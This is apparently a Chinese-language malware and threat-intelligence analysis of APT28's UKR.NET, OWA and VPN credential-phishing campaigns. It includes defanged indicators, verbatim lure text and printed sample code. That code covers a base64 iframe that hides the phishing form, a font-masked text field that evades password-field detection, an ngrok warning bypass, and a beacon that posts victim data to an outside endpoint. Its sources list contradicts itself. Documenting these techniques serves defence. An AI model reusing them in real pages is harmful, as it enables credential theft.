# [APT] APT28借高仿UKR.NET网页邮箱登录框与PDF链接窃取政军凭据

* **攻击类型**：定向鱼叉式网络钓鱼（Spearphishing）与高仿网页登录框凭据窃取（Web Credential Phishing），融合 PDF 诱饵内嵌短链、多层免费云托管与反向代理隧道中继、浏览器内浏览器（Browser-in-the-Browser）弹窗及交互式双因素认证（2FA）/ CAPTCHA 实时中继。
* **活跃时间与地区**：
  * **长期针对乌克兰 UKR.NET 行动**：本地捕获样本最早见于 `2024-01-22`；Recorded Future Insikt Group 于 `2024-06` 至 `2025-04` 期间持续追踪到针对乌克兰主流网页邮箱与新闻门户 **UKR.NET** 用户的凭据收割活动，共识别出 **42 条**新增凭据收割攻击链与 **20 余份**关联钓鱼 PDF 诱饵文件。
  * **2025 年跨地域与多品牌扩展行动**：`2025-02` 至 `2025-09` 期间，APT28（BlueDelta）将同源基础设施与脚本体系扩展至土耳其能源与核研究机构（土耳其可再生能源领域科研人员）、欧洲智库、北马其顿军事机构、乌兹别克斯坦 IT 集成商及葡语目标人群。
* **涉事软件与样本**：
  * **归属威胁组织**：俄罗斯总参谋部情报总局（GRU）关联 APT 组织 **APT28**（别名 `BlueDelta`、`Fancy Bear`、`Forest Blizzard`）。
  * **仿冒平台与品牌**：`UKR.NET`（`mail.ukr.net` / `accounts.ukr.net`）、`Microsoft Outlook Web Access (OWA)`、`Sophos VPN`、`Google` 账号密码重置页。
  * **滥用短链与免费托管/API 基础设施**：
    * 短链服务：`doads[.]org`、`in[.]run`（`ln[.]run`）、`t[.]ly`、`tiny[.]cc`、`tinyurl[.]com`、`linkcuts[.]com` / `linkcuts[.]org`、`shorturl[.]at`。
    * 免费静态托管与博客重定向域名（Byet Internet Services / InfinityFree / Blogger）：`*.html-5[.]me`（如 `ukraine[.]html-5[.]me`）、`*.is-great[.]org`（如 `ukrainesafe[.]is-great[.]org`）、`*.mydiscussion[.]net`、`*.rf[.]gd`（如 `account-security-googie[.]rf[.]gd`）、`*.synergize[.]co`、`*.my-board[.]org`（如 `account-security-googie[.]my-board[.]org`）、`*.kesug[.]com`（如 `config-settings[.]kesug[.]com`）、`*.wuaze[.]com`（如 `account-settings-shsvchx[.]wuaze[.]com`）、`*.blogspot[.]com`、`*.talebco[.]ir`。
    * 免费 API / Webhook 载荷与信标服务：`run[.]mocky[.]io`、`webhook[.]site`（`3791f8c0-1308-4c5b-9c82-0dc416aeb9c4`、`e8ae3bbd-ab02-46b7-b84c-f5f4baa5d7c7`、`ff237e88-cbaf-4b0b-b787-6e2f1f2c926f`）、`enmrgkf41bifd[.]x[.]pipedream[.]net`。
    * 动态 DNS（DNS EXIT）与内网穿透反向代理隧道：`kfghjerrlknsm[.]line[.]pm`（端口 `11962`、`15254`）、`jkbfgkjdffghh[.]linkpc[.]net`（端口 `10176`、`17461`、`1501`、`15018`、`8564`、`1437`）、`*.serveo[.]net`（如 `5ae39a1b39d45d08f947bdf0ee0452ae[.]serveo[.]net`）、`*.ngrok-free[.]app`（2025 年 3–4 月注册 11 个 ngrok v3 域名，如 `abaf-5-135-199-21[.]ngrok-free[.]app`、`efbc-51-161-109-50[.]ngrok-free[.]app`、`d3ef-2804-37f8-400-2cbf-4996-e46a-4802-5c08[.]ngrok-free[.]app`）。
  * **仿冒域名、C2 服务器与脚本端点**：
    * 仿冒域：`accounts[.]ukr[.]com`（样本内模拟地址栏将 `.net` 替换为 `.com`）、`ukrinet[.]com`、`ukrainnet[.]com`、`account-security-googie[.]my-board[.]org` / `account-security-googie[.]rf[.]gd`（将 `google` 拼写仿冒为 `googie`）。
    * 后端节点与上传脚本：`202[.]55[.]80[.]225:35770`（本地实样 C2）、`5[.]135[.]199[.]21`（法国，TCP 4430 端口运行定制 HTTP 服务，TLS 证书 CN 为 `jkbfgkjdffghh[.]linkpc[.]net`）、`51[.]161[.]109[.]50`（加拿大，TCP 35780 端口运行定制 HTTP 服务）、`179[.]43[.]141[.]80`（瑞士）、`18[.]157[.]68[.]73`、`3[.]67[.]15[.]169`、`185[.]27[.]134[.]125`、`172[.]111[.]206[.]103`、`73[.]80[.]9[.]137`；PHP 收割脚本 `/sogfdshxncvsad/npp[.]php`、`/uzdfbdhyzxjc/ald[.]php`、`/sidsixcnvxcucx/ald[.]php`。
  * **本地关联真实样本（`report.html`）**：
    * 文件名：`report.html`（大小 `60,458` 字节）
    * SHA-256：`8d6a24eac7a90860edaf6721856ff11ce0cff9dd3dc9c2b546a3fdf9d15be4ed`
    * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/APT28_(Forest_Blizzard_UKR.NET_P_8d6a24eac7a9_8d6a24eac7a90860edaf6721856ff11ce0cff9dd3dc9c2b546a3fdf9d15be4ed.zip` 及解包载荷 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/APT28_(Forest_Blizzard_UKR.NET_P_8d6a24eac7a90860.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：投递安全告警 PDF、合法智库报告或脱机登录审计 HTML 诱饵

* **行为序列与强迫交互**：
  1. **PDF 安全告警信投递（UKR.NET 主线）**：APT28（BlueDelta）向乌克兰 UKR.NET 邮箱用户发送钓鱼邮件，附件为伪装成官方账号安全通知的 PDF 文档（Insikt Group 共捕获 20 余份不同哈希的 PDF 诱饵），以此绕过直接扫描邮件正文 URL 的邮件安全网关与自动化沙箱检测。PDF 内文告知受害者其 UKR.NET 账号存在“可疑活动”，并敦促点击文档内嵌的短链或免费托管超链接前往“重置密码”。
  2. **合法专业报告预览掩护（2025 年 OWA 扩展线）**：在 `2025-02` 与 `2025-07` 的行动中，攻击者先通过 `shorturl[.]at/Be4Xe` 等短链或带目标邮箱参数（`?u=<目标邮箱>`）的链接，将受害者引向首跳 `Webhook[.]site` 页面。该页面通过 `<object type="application/pdf">` 在浏览器中先加载一份真实的权威机构 PDF 报告并停留 **2 秒**，营造正在打开正常公文或研究报告的假象：
     * `2025-02-06` 行动：嵌入海湾研究中心（Gulf Research Center, GRC）真实报告 *“Strategic and Political Implications for Israel and Iran: The Day After War”*（`hxxps://www[.]grc[.]net/documents/68527c604ba00StrategicandPoliticalImplicationsforIsraelandIran2[.]pdf`）。
     * `2025-07-16` 行动：针对土耳其可再生能源研究人员，嵌入 EcoClimate 基金会真实报告 *“CLIMATE ACTION AS A STRATEGIC PRIORITY FOR THE NEW PACT FOR THE MEDITERRANEAN”*（`hxxps://eccoclimate[.]org/wp-content/uploads/2025/07/MATTCCh-Pact4MED[.]pdf`）。
  3. **脱机 HTML 异常登录审计表诱饵（本地样本 `report.html` 路径）**：在针对乌克兰政军目标的离线 HTML 投递变体（`8d6a24eac7a9`）中，受害者打开邮件附件 `report.html` 后，页面直接热链 UKR.NET 官方徽标，展示一张标题为「详细信息（Детальна інформація）」的异常会话审计表，罗列来自白俄罗斯、保加利亚、德国、土耳其、亚美尼亚与捷克 IP 的 14 条可疑登录/双因素认证失败记录，并引导受害者点击绿色的「更改密码（Зміна пароля）」按钮。
* **真实诱骗原话 / 界面文案**：

> **【本地样本 `report.html` 脱机审计表界面文案（乌克兰语原文与直译）】**
> * 标题：`"Детальна інформація"`（详细信息）
> * 异常会话记录示例：
>   * `"неділя, 14 січня | Невдала спроба увімкнути двохетапну перевірку | Windows Firefox 91 (Windows 7) | 128.140.241.11 | Білорусь"`（1月14日星期日 | 启用两步验证失败 | Windows Firefox 91 (Windows 7) | 128.140.241.11 | 白俄罗斯）
>   * `"Підозріла спроба входу в скриньку: розпочато процедуру додаткової автентифікації користувача"`（可疑邮箱登录尝试：已启动用户附加身份验证程序）
>   * `"Незвична спроба входу у скриньку"`（异常邮箱登录尝试）
> * 恐吓引导与按钮：`"Це хтось інший? Будь ласка змінити пароль, щоб підвищити рівень безпеки вашого акаунта."`（这是其他人吗？请更改密码以提高您账号的安全性。）
> * 操作按钮：`"Зміна пароля"`（更改密码）
> * 底部安全提示：`"Пароль – це унікальний ключ від вашої поштової скриньки. Тому ми радимо дотримуватися рекомендацій зі створення безпечного пароля і час від часу змінювати його заради вашої безпеки."`（密码是您邮箱的唯一钥匙。因此，为了您的安全，我们建议遵循创建安全密码的建议并定期更换。）

![阶段 1 实景（本机实拍）：本地样本 report.html 在脱机浏览器渲染的乌克兰语 UKR.NET 异常登录会话历史告警表](../../assets/samples/web/8d6a24eac7a9_offline_browser.png)

#### 阶段 2：多层重定向、地址栏伪装与动态载荷挂载

* **行为序列与强迫交互**：
  1. **6 至 7 级基础设施跳板流转（Online Phishing 链路）**：自 early 2024 年西方执法机构（FBI/NSA/US Cyber Command）摧毁 APT28 此前用于托管 Python 钓鱼脚本的被控 Ubiquiti 路由器后，BlueDelta 转向“一次性免费互联网基础设施 + 反向代理隧道”的 6～7 层结构：
     * **第 1 层**：PDF 内嵌短链（`doads[.]org`、`linkcuts[.]com`/`org`、`tinyurl[.]com`、`tiny[.]cc`、`t[.]ly`、`in[.]run`、`shorturl[.]at`）或免费域名跳板（如 `ukraine[.]html-5[.]me`、`ukrainesafe[.]is-great[.]org`、`*.blogspot[.]com`、`*.rf[.]gd`）。
     * **第 2 层**：托管真实钓鱼 HTML/JS 的免费 API/Webhook 服务（`run[.]mocky[.]io/v3/...` 或 `webhook[.]site/...`）。其中 2025 年 OWA 战役利用 `<meta http-equiv="refresh" content="2; url=...">` 在展示合法 PDF 2 秒后自动跳往第二段 `webhook[.]site` 钓鱼页。
     * **第 3 层**：反向代理隧道与动态域名（DNS EXIT 域名如 `kfghjerrlknsm[.]line[.]pm:11962`、`jkbfgkjdffghh[.]linkpc[.]net:17461` 解析至 ngrok EC2 IP；或直接指向 `*.serveo[.]net` 与 11 个 `*.ngrok-free[.]app` 隧道）。为防止受害者在交互时看到 ngrok 官方弹出的安全警告拦截页，攻击者在脚本中专门注入了 `req.setRequestHeader("ngrok-skip-browser-warning", "1");`。
     * **第 4 层**：位于法国（`5[.]135[.]199[.]21:4430`）与加拿大（`51[.]161[.]109[.]50:35780`）的独立后端服务器。
  2. **浏览器地址栏伪造（`history.pushState`）**：在 `2025-02` 与 `2025-07` 的 OWA 钓鱼页加载时，脚本立即调用 `window.history.pushState({}, document.title, '/owa/')` 或 `'/pdfviewer?pdf=browser'`，将浏览器地址栏显示路径篡改为微软 OWA 登录路径或 PDF 阅读器路径，掩盖实际的 `webhook[.]site` 路径特征。
  3. **脱机点击触发 BitB 假浏览器窗体与 Base64 `<iframe>`（本地样本 `report.html`）**：受害者在 `report.html` 中点击「更改密码（`#opn1`）」后，页面以淡入动画弹出一个可拖拽、含最小化/最大化/关闭按钮的伪造桌面浏览器窗口（`#window`）。该假窗口顶部标题栏显示 `UKR.NET` 官方图标与 `"Пошта @ ukr.net"`，下方模拟地址栏绘制灰色挂锁 SVG 图标并显示极具迷惑性的仿冒域名 `https://accounts.ukr.com/login/?client_id=9TFMHJACHt5KxBm2sQWS`（仅将 `.net` 替换为 `.com`），同时通过 JavaScript 将 40KB+ 的 Base64 字符串解码注入 `data:text/html;base64,` 无边框 `<iframe>` 完成登录表单渲染。
* **真实诱骗原话 / 界面文案**：

> **【本地样本 `report.html` 假浏览器窗口标题栏与地址栏文案】**
> * 窗口标题：`"Пошта @ ukr.net"`（邮箱 @ ukr.net）
> * 模拟地址栏：`https://accounts.ukr.com/login/?client_id=9TFMHJACHt5KxBm2sQWS`

#### 阶段 3：高仿多品牌登录框、密码报错重输诱导与交互式 2FA 收割

* **行为序列与强迫交互**：
  1. **像素级多品牌高仿登录与改密页面**：
     * **UKR.NET 高仿登录页（2024–2025 主线）**：完整复刻 UKR.NET 网页邮箱双栏布局，左侧展示“即时邮件投递（МИТТЄВА ДОСТАВКА ЛИСТІВ）”插画，右侧为预带 `@ukr.net` 后缀的邮箱名与密码输入框、“他人电脑”复选框及绿色“继续”按钮。
     * **Microsoft OWA（含土耳其语与密码过期变体）**：`2025-02` 与 `2025-07` 针对性使用登录主题页，利用 URL 查询参数 `?u=` 自动预填受害者邮箱地址；`2025-09-11` 在 InfinityFree 域名（`account-settings-shsvchx[.]wuaze[.]com/uzdfbdhyzxjc` 与 `/sidsixcnvxcucx`）上线两套 OWA“密码已过期（Expired Password）”强制改密页。
     * **Sophos VPN 密码重置页（`2025-06-04`）**：部署于 `config-settings[.]kesug[.]com/sogfdshxncvsad`，假冒面向欧盟智库的 Sophos VPN 密码重置门户，利用 `eruvl=` 携带 32 字节十六进制受害者唯一标识，校验旧密码与新密码输入。
     * **Google 葡萄牙语密码重置页（`2025-04-15`）**：部署于拼写仿冒域 `account-security-googie[.]my-board[.]org` 与 `account-security-googie[.]rf[.]gd`，以葡萄牙语提示重置 Google 密码。
  2. **本地样本 `report.html` 四阶段交互状态机（登录 → 2FA 通道选择 → 验证码 → 改密）**：
     * **第一步（`#first` 主登录）**：渲染 `"Пошта"` 表单，要求填写 `Ім'я скриньки`（`@ukr.net`）与 `Пароль`。若后端回传 `"BAD"`（或线上版回传 `"FAIL"`），界面将两个输入框标红并提示 `"Неправильні дані"`（数据错误），强迫受害者核对并重新输入真实密码。
     * **第二步（`#second` 动态 2FA 方式选择）**：攻击者后端拿着窃取的凭据实时尝试登录真实邮箱触发双因素校验后，向钓鱼页返回 `"DATA=..."` JSON 列表；前端脚本调用 `setInp()` 动态生成单选框，提示此次登录“看起来异常”，要求受害者选择接收验证码的联系方式。
     * **第三步（`#third` 6 位验证码拦截）**：用户点选联系方式后进入 6 位数字验证码输入界面，诱导交出手机短信或邮箱二次验证码。
     * **第四步（`#last` 强迫设置新密码）**：待后端完成会谈或反馈 `"Finaly"`（线上版为 `"END"`）指令后，页面切换至修改密码表单，继续套取受害者输入的新密码与确认密码。
* **真实诱骗原话 / 界面文案**：

> **【Recorded Future 捕获 UKR.NET 高仿登录页界面文案（乌克兰语原文与直译）】**
> * 宣传标语：`"МИТТЄВА ДОСТАВКА ЛИСТІВ / Швидкість доставки повідомлень – менше однієї секунди."`（即时投递邮件 / 邮件投递速度——不到一秒。）
> * 登录框标题与字段：`"Пошта"`（邮箱）、`"Ім'я скриньки @ukr.net"`（邮箱名 @ukr.net）、`"Пароль"`（密码）、`"Чужий комп'ютер"`（他人电脑）、`"Продовжити"`（继续）、`"Не вдається увійти?"`（无法登录？）、`"Створити скриньку"`（创建邮箱）。
>
> **【本地样本 `report.html` Base64 内层四阶段交互原话（乌克兰语原文与直译）】**
> * 报错强迫重输：`"Неправильні дані"`（信息/凭据有误）
> * 二阶段 2FA 诱导：`"Ця спроба входу виглядає незвичайно. Підтвердьте, що це ви, за допомогою коду, який ми відправимо на вибраний контакт."`（此次登录尝试看起来异常。请通过我们发送至选定联系人的验证码确认这是您本人。）｜按钮：`"Отримати код"`（获取代码）、`"Немає доступу до цих контактів?"`（无法访问这些联系人？）
> * 三阶段 验证码框：`"Лист надіслано на ..."`（信件/通知已发送至 ……）、`"Введіть код підтвердження"`（输入验证码）、`"Увійти"`（登录）、`"Отримати новий код"`（获取新代码）
> * 四阶段 改密表单：`"Придумайте пароль:"`（设置新密码：）、`"Введіть пароль повторно:"`（再次输入密码：）、`"Зберегти зміни"`（保存更改）

![阶段 3 实景（报告原图）：APT28 部署的高仿 UKR.NET 网页邮箱登录凭据收割页（Recorded Future）](../../assets/report_screenshots/p2_cred/www-recordedfuture-com-2c21673e5a_c3fc2d09.png)

#### 阶段 4：实时信标追踪、凭据与 CAPTCHA 中继回传及合法门户重定向掩护

* **行为序列与强迫交互**：
  1. **页面打开即发追踪信标（Page-Opened Beacon）**：在 2025 年 OWA 与 Sophos VPN 页面加载瞬间，JavaScript 自动读取 URL 中的 `?u=<email>` 或 `?eruvl=<32-byte-hex-id>` 参数，通过 `XMLHttpRequest` 向 `Webhook[.]site` 或 `npp[.]php` 发送 JSON 格式的 `{"page_opened": user}` 信标，同时在服务端记录受害者 IP 与 User-Agent；2024 年版 UKR.NET 钓鱼脚本还调用 `$.getJSON('hxxps://httpbin[.]org/ip')` 主动获取受害者公网 IP。
  2. **双向实时中继 CAPTCHA 与凭据提交**：在 UKR.NET 行动中，页面加载即调用 `captcha()` 向后端隧道（如 `kfghjerrlknsm[.]line[.]pm:11962/captcha` 或 `202[.]55[.]80[.]225:35770/captcha`）拉取状态，并通过 `send(data)` 将账号、密码、2FA 选择与 6 位验证码实时 POST 至后端；后端可根据实时登录真实邮箱的结果返回 `"AGAIN"`、`"BAD"`/`"FAIL"`、`"DATA=..."`、`"Finaly"`/`"END"` 或 `"Redirect"`，实现全自动化的 2FA 与验证码实时接管。
  3. **提交后延时跳往真实目标门户或公文掩护**：为降低受害者怀疑，所有变体在完成凭据 POST 后均于 `500ms`～`1000ms` 内自动跳转至真实业务系统或原始诱饵文档：
     * UKR.NET 变体：收到 `"Redirect"` 后跳往 `http://mail.ukr.net/`。
     * OWA（2025-02 / 2025-07）变体：1 秒后跳往原始 GRC 或 EcoClimate 真实 PDF 文档。
     * Sophos VPN（2025-06）变体：500ms 后跳往某欧洲智库真实 Sophos VPN 门户的 `4443` 端口。
     * OWA 密码过期（2025-09）变体：分别跳往北马其顿某军事机构的真实 OWA 登录页与乌兹别克斯坦某 IT 集成商的真实 OWA 登录页。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面提示原话（提交后由前端脚本直接延时跳转至真实门户或 PDF）。

![阶段 4 实景（报告原图）：UKR.NET 仿冒页用于向隧道域名 kfghjerrlknsm.line.pm:11962 回传凭据与中继 CAPTCHA 的 JavaScript 代码（Recorded Future）](../../assets/report_screenshots/p2_cred/www-recordedfuture-com-2c21673e5a_6fec04ba.png)

---


![阶段 3 实景（同序列通用参照）：脱机诱饵触发后展开的通用在线密码收集表单界面参照（非本样本品牌页，仅展示同序列 Enter password 表单交互形态）](../../assets/samples/web/8f04100e8545_offline_browser.png)

### 真实样本静态逆向与代码对抗特征

1. **本地实样 `report.html`（SHA-256 `8d6a24eac7a90860edaf6721856ff11ce0cff9dd3dc9c2b546a3fdf9d15be4ed`）核心对抗手法**：
   * **Base64 `data:text/html` Iframe 隐藏整套表单**：外层 HTML（60,458 字节）表面仅是一张异常登录记录表与模拟浏览器窗体 `#window`，不包含任何明文 `<input>` 登录表单；尾部通过以下脚本动态构建全屏内嵌框架，使只解析外层 DOM 的静态邮件/网页检测器无法发现密码输入框：
     ```javascript
     var ifrm = document.createElement("iframe");
     ifrm.setAttribute("src", 'data:text/html;base64,'+content);
     ifrm.frameBorder="0";
     ifrm.id="content";
     document.getElementById('window').appendChild(ifrm);
     ```
   * **WebFont 掩码伪装 `<input type="text">` 规避 `type="password"` 特征**：解码 Base64 内层后可见，其邮箱密码与重置密码输入框均刻意使用 `type="text"`，而非标准的 `type="password"`，并外链开源字体 `text-security-disc.woff` 将明文显示为圆点，直接绕过基于 `<input type="password">` 的启发式钓鱼检测规则：
     ```html
     <style>@font-face{ font-family: text-security-disc; src: url("https://raw.githubusercontent.com/noppa/text-security/master/dist/text-security-disc.woff");}</style>
     <input type="text" name="password" maxlength="128" value="" class="_2yPTK9xQ" required="" style="-webkit-text-security: disc; font-family: text-security-disc;" oninput="success()">
     ```
   * **Browser-in-the-Browser（BitB）模拟窗口与混合资产热链**：外层 `#title-bar` 与 `#url-bar` 使用 CSS 与原生鼠标拖拽事件绘制暗色浏览器标题栏及地址栏，一方面热链真实 `https://accounts.ukr.net/login/favicon.ico` 与 `https://accounts.ukr.net/login/css/bundle.css?7a8389c0`、`https://upst.fwdcdn.com/img/top-logo-ua-mod3.gif` 维持像素级保真，另一方面在假地址栏显示高仿错拼域名 `https://accounts.ukr.com/login/?client_id=9TFMHJACHt5KxBm2sQWS`。
   * **状态机式双向 C2 中继（`http://202.55.80.225:35770`）**：内层脚本 `send(data)` 根据服务器响应指令动态切换交互阶段（`"BAD"` 标红提示错误、`"DATA=..."` 动态渲染 2FA 单选列表、`"Finaly"` 切入密码修改页、`"Redirect"` 跳回 `http://mail.ukr.net/`、`"AGAIN"` 重试 POST）。

2. **Recorded Future 报告披露的线上演进代码特征**：
   * **绕过 ngrok 警告拦截页（`2025-03`–`2025-04`）**：在所有发往 ngrok 隧道的 `XMLHttpRequest` 中插入请求头以静默跳过 ngrok 的浏览器安全提醒页：
     ```javascript
     req.setRequestHeader("ngrok-skip-browser-warning", "1");
     ```
   * **受害者公网 IP 采集与自动 URL 自定位 Webhook 信标（`2024`–`2025`）**：早期通过 `$.getJSON('hxxps://httpbin[.]org/ip')` 获取 IP；`2025-02` 起改为在隐藏表单 `<input type="hidden" id="href">` 自动写入 `window.location.href` 作为外传目标（减少手工改写外传 URL 的运维成本），发送 `{"page_opened": user}` 后利用 `window.history.pushState` 改写地址栏：
     ```javascript
     const urlParams = new URLSearchParams(window.location.search);
     const user = urlParams.get('u');
     document.getElementById('usernamehidden').value = user;
     document.getElementById('href').value = window.location.href;

     var xhr = new XMLHttpRequest();
     xhr.open('POST', document.getElementById('href').value);
     xhr.setRequestHeader('Content-Type', 'application/json');
     xhr.send(JSON.stringify({"page_opened": user}));
     window.history.pushState({}, document.title, '/pdfviewer?pdf=browser');
     ```
   * **表单校验与延时重定向掩护（`myFunction` / `defun`）**：OWA 变体通过 `myFunction()` 同步 POST JSON 后于 1000ms 跳转原始合法 PDF；Sophos VPN 与 2025-09 OWA 过期变体使用异步 `defun()` 校验 `eruvl` 标识与密码复杂度后 POST 至 `npp.php` / `ald.php` 并 `await sleep(500)` 跳回真实门户。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Recorded Future: BlueDelta's Persistent Campaign Against UKR.NET](https://www.recordedfuture.com/research/bluedeltas-persistent-campaign-against-ukrnet)
  * [Recorded Future: GRU-Linked BlueDelta Evolves Credential Harvesting](https://www.recordedfuture.com/research/gru-linked-bluedelta-evolves-credential-harvesting)
* **真实下载样本**：
  * **SHA-256**：`8d6a24eac7a90860edaf6721856ff11ce0cff9dd3dc9c2b546a3fdf9d15be4ed`（来源：MalwareBazaar，`https://bazaar.abuse.ch/sample/8d6a24eac7a90860edaf6721856ff11ce0cff9dd3dc9c2b546a3fdf9d15be4ed/`）
  * **本地样本总库归档路径**：
    * 原始归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/APT28_(Forest_Blizzard_UKR.NET_P_8d6a24eac7a9_8d6a24eac7a90860edaf6721856ff11ce0cff9dd3dc9c2b546a3fdf9d15be4ed.zip`
    * 解包 HTML 载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/APT28_(Forest_Blizzard_UKR.NET_P_8d6a24eac7a90860.html`
* 无外部权威网页报告链接（本篇为基于本地真实归档样本整理的分析档案，原始样本来源标注为 MalwareBazaar `APT28 / UKR` 标签归档）。
* 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/APT28_(Forest_Blizzard_UKR.NET_P_8d6a24eac7a9_8d6a24eac7a90860edaf6721856ff11ce0cff9dd3dc9c2b546a3fdf9d15be4ed.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/APT28_(Forest_Blizzard_UKR.NET_P_8d6a24eac7a90860.html`
